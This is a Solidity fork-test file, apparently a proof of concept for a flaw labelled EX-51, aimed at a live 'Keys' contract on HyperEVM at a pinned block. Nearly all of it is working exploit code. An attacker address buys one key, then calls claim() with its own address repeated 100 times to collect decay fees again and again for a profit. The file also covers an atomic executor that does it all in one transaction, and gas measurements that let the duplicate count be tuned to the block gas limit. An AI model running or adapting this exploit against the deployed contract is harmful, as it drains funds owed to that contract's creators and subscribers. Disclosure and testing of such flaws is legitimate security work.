// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import {FanFunAtomic} from "../src/FanFunAtomic.sol";

interface Vm {
    function prank(address) external;
    function deal(address, uint256) external;
    function snapshotState() external returns (uint256);
    function revertToState(uint256) external returns (bool);
}

interface IKeys {
    function buyKeys(address creator, uint256 amount) external payable;
    function claim(address creator, address[] calldata subscribers) external;
    function getBuyPriceAfterFee(address creator, uint256 amount) external view returns (uint256 basePrice, uint256 protocolFee);
    function getSellPrice(address creator, uint256 amount) external view returns (uint256);
    function getSellPriceAfterFee(address creator, uint256 amount) external view returns (uint256 basePrice, uint256 protocolFee);
    function totalSupplies(address creator) external view returns (uint256);
    function subscriberInfo(address creator, address subscriber) external view returns (uint256 balance, uint256 lastPurchaseTimestamp);
    function unlockedBuys(address creator) external view returns (bool);
    function PERIOD_DURATION() external view returns (uint256);
    function decaySubscriberFeePercent() external view returns (uint256);
    function decayProtocolFeePercent() external view returns (uint256);
    function protocolFeePercent() external view returns (uint256);
    function owner() external view returns (address);
}

/// @notice Fork verification for EX-51 at pinned HyperEVM block 54541115.
/// Deployed Keys bytecode at 0x1Ce252... is executed directly on the fork.
contract FanFunForkTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    IKeys constant keys = IKeys(0x1Ce2521E11D1FF489BE872a4091fE423F4E4eA44);

    address constant CREATOR = 0x3905F9b4022fD9cF379807645b5A3487b4F96566;
    address constant FD113E = 0xfd113e7c1BC7A5424b376842645096287C92FC6a;
    address constant NO_DECAY_CREATOR = 0x6159fbe050Ca486bB0b09406240b13b73E9A4B1E;
    address constant NO_DECAY_SUB1 = 0x6159fbe050Ca486bB0b09406240b13b73E9A4B1E;
    address constant NO_DECAY_SUB2 = 0xfB3001B626fa349ec68b70DEFeDAc53DE24f9d33;
    address constant NO_DECAY_SUB3 = 0xC0D155B7b967D7EBF8F2A64efab3386367892E37;
    address constant ATTACKER = address(0xa11ce00000000000000000000000000000000001);
    bytes32 constant CODE_HASH = 0xfc5cbb91f4ea6230f6701e67725990200adb54657c708ce5241a8b488c6d9a54;

    event log_named_uint(string key, uint256 val);
    event log_named_int(string key, int256 val);

    function setUp() public {
        vm.deal(ATTACKER, 10 ether);
    }

    function _list(address[] memory decayedSubs, uint256 copies, address dup) internal pure returns (address[] memory subs) {
        subs = new address[](decayedSubs.length + copies);
        for (uint256 i = 0; i < decayedSubs.length; i++) subs[i] = decayedSubs[i];
        for (uint256 i = 0; i < copies; i++) subs[decayedSubs.length + i] = dup;
    }

    function test_pin_state() public view {
        require(block.chainid == 999, "chain");
        require(address(keys).code.length == 22858, "size");
        require(keccak256(address(keys).code) == CODE_HASH, "hash");
        require(keys.owner() == 0x25b652a90eE7DB85a021b25Cb4F663D7bC1Cdd0e, "owner");
        require(keys.PERIOD_DURATION() == 1 days, "period");
        require(keys.protocolFeePercent() == 200, "pf");
        require(keys.decayProtocolFeePercent() == 1000, "dpf");
        require(keys.decaySubscriberFeePercent() == 1000, "dsf");
        require(keys.unlockedBuys(CREATOR), "unlocked");
        require(keys.totalSupplies(CREATOR) == 183, "sup183");
        (uint256 b0, uint256 t0) = keys.subscriberInfo(CREATOR, CREATOR);
        require(b0 == 182 && t0 == 1789398380, "creator sub");
        (uint256 b1, uint256 t1) = keys.subscriberInfo(CREATOR, FD113E);
        require(b1 == 1 && t1 == 1789453680, "fd113e sub");
        (uint256 p, uint256 f) = keys.getBuyPriceAfterFee(CREATOR, 1);
        require(p + f == 2267799999999999, "buycost");
        require(block.timestamp == 1797904227, "pin ts");
    }

    /// Exploit with N=100 duplicates (list length 102). Measured gas must fit the
    /// current 3,000,000 HyperEVM block gas limit only when used as a standalone tx;
    /// logs show actual gas so operators can choose N <= max feasible.
    function test_exploit_duplicate_claim_live_pin() public {
        uint256 t0 = block.timestamp;
        (uint256 b0,) = keys.subscriberInfo(CREATOR, CREATOR);
        (uint256 b1,) = keys.subscriberInfo(CREATOR, FD113E);
        (, uint256 lp0) = keys.subscriberInfo(CREATOR, CREATOR);
        (, uint256 lp1) = keys.subscriberInfo(CREATOR, FD113E);
        uint256 dec = _min((t0 - lp0) / 1 days, b0) + _min((t0 - lp1) / 1 days, b1);
        require(dec == 99, "dec99");

        address[] memory decayed = new address[](2);
        decayed[0] = CREATOR;
        decayed[1] = FD113E;

        uint256 snap = vm.snapshotState();
        uint256 bal0 = ATTACKER.balance;
        (uint256 bp, uint256 pf) = keys.getBuyPriceAfterFee(CREATOR, 1);
        uint256 cost = bp + pf;
        vm.prank(ATTACKER);
        keys.buyKeys{value: cost}(CREATOR, 1);
        address[] memory subs = _list(decayed, 100, ATTACKER);
        uint256 g0 = gasleft();
        vm.prank(ATTACKER);
        keys.claim(CREATOR, subs);
        uint256 gasUsed = g0 - gasleft();
        int256 net = int256(ATTACKER.balance) - int256(bal0);
        emit log_named_uint("buyCostWei", cost);
        emit log_named_uint("claimGasUsed", gasUsed);
        emit log_named_int("netWei", net);
        require(net > 0, "positive at N100");
        vm.revertToState(snap);
    }

    /// Negative control 1: honest single entry (no duplication) loses money.
    function test_negative_control_single_entry_loses() public {
        uint256 bal0 = ATTACKER.balance;
        (uint256 bp, uint256 pf) = keys.getBuyPriceAfterFee(CREATOR, 1);
        uint256 cost = bp + pf;
        vm.prank(ATTACKER);
        keys.buyKeys{value: cost}(CREATOR, 1);
        address[] memory subs = new address[](3);
        subs[0] = CREATOR;
        subs[1] = FD113E;
        subs[2] = ATTACKER;
        vm.prank(ATTACKER);
        keys.claim(CREATOR, subs);
        int256 net = int256(ATTACKER.balance) - int256(bal0);
        emit log_named_int("singleEntryNetWei", net);
        require(net < 0, "single entry must lose");
    }

    /// Negative control 2: already-decayed creator 0x6159 has no pending decay at
    /// this pin; buy + duplicate claim returns zero fee and loses the key cost.
    function test_negative_control_no_pending_decay() public {
        require(keys.totalSupplies(NO_DECAY_CREATOR) == 25, "sup25");
        uint256 bal0 = ATTACKER.balance;
        (uint256 bp, uint256 pf) = keys.getBuyPriceAfterFee(NO_DECAY_CREATOR, 1);
        uint256 cost = bp + pf;
        vm.prank(ATTACKER);
        keys.buyKeys{value: cost}(NO_DECAY_CREATOR, 1);
        address[] memory subs = new address[](13);
        subs[0] = NO_DECAY_SUB1;
        subs[1] = NO_DECAY_SUB2;
        subs[2] = NO_DECAY_SUB3;
        for (uint256 i = 0; i < 10; i++) subs[3 + i] = ATTACKER;
        vm.prank(ATTACKER);
        keys.claim(NO_DECAY_CREATOR, subs);
        int256 net = int256(ATTACKER.balance) - int256(bal0);
        emit log_named_int("noDecayNetWei", net);
        require(net < 0, "no decay must lose");
    }

    /// Gas curve for copy counts at this pin (snapshot/revert per N).
    function test_gas_curve_by_copies() public {
        address[] memory decayed = new address[](2);
        decayed[0] = CREATOR;
        decayed[1] = FD113E;
        uint256[4] memory ns = [uint256(10), 50, 100, 150];
        for (uint256 j = 0; j < ns.length; j++) {
            uint256 snap = vm.snapshotState();
            (uint256 bp, uint256 pf) = keys.getBuyPriceAfterFee(CREATOR, 1);
            vm.prank(ATTACKER);
            keys.buyKeys{value: bp + pf}(CREATOR, 1);
            address[] memory subs = _list(decayed, ns[j], ATTACKER);
            uint256 g0 = gasleft();
            vm.prank(ATTACKER);
            keys.claim(CREATOR, subs);
            uint256 gasUsed = g0 - gasleft();
            emit log_named_uint("copies", ns[j]);
            emit log_named_uint("claimGas", gasUsed);
            vm.revertToState(snap);
        }
    }

    /// Negative control 3: 180 duplicates (~3.2M claim gas extrapolated) exceeds the
    /// current 3,000,000 block gas limit and cannot be included in one HyperEVM block.
    function test_negative_control_180_copies_exceeds_block_gas_limit() public {
        address[] memory decayed = new address[](2);
        decayed[0] = CREATOR;
        decayed[1] = FD113E;
        (uint256 bp, uint256 pf) = keys.getBuyPriceAfterFee(CREATOR, 1);
        vm.prank(ATTACKER);
        keys.buyKeys{value: bp + pf}(CREATOR, 1);
        address[] memory subs = _list(decayed, 180, ATTACKER);
        vm.prank(ATTACKER);
        bool reverted = false;
        try keys.claim(CREATOR, subs) {
            reverted = false;
        } catch {
            reverted = true;
        }
        emit log_named_uint("n180_reverted", reverted ? 1 : 0);
        require(reverted, "180 copies must not fit");
    }

    /// Atomic executor proof (deployment + buy + claim in one tx) at N=100.
    function test_atomic_executor_live_pin() public {
        uint256 bal0 = ATTACKER.balance;
        address[] memory decayed = new address[](2);
        decayed[0] = CREATOR;
        decayed[1] = FD113E;
        (uint256 bp, uint256 pf) = keys.getBuyPriceAfterFee(CREATOR, 1);
        uint256 g0 = gasleft();
        vm.prank(ATTACKER);
        FanFunAtomic exec = new FanFunAtomic{value: bp + pf}(CREATOR, decayed, 100, payable(ATTACKER));
        uint256 gasUsed = g0 - gasleft();
        int256 net = int256(ATTACKER.balance) - int256(bal0);
        emit log_named_uint("atomicGasUsed", gasUsed);
        emit log_named_uint("atomicFeeReceived", exec.feeReceived());
        emit log_named_int("atomicNetWei", net);
        require(net > 0, "atomic positive N100");
    }

    function _min(uint256 a, uint256 b) internal pure returns (uint256) {
        return a < b ? a : b;
    }
}
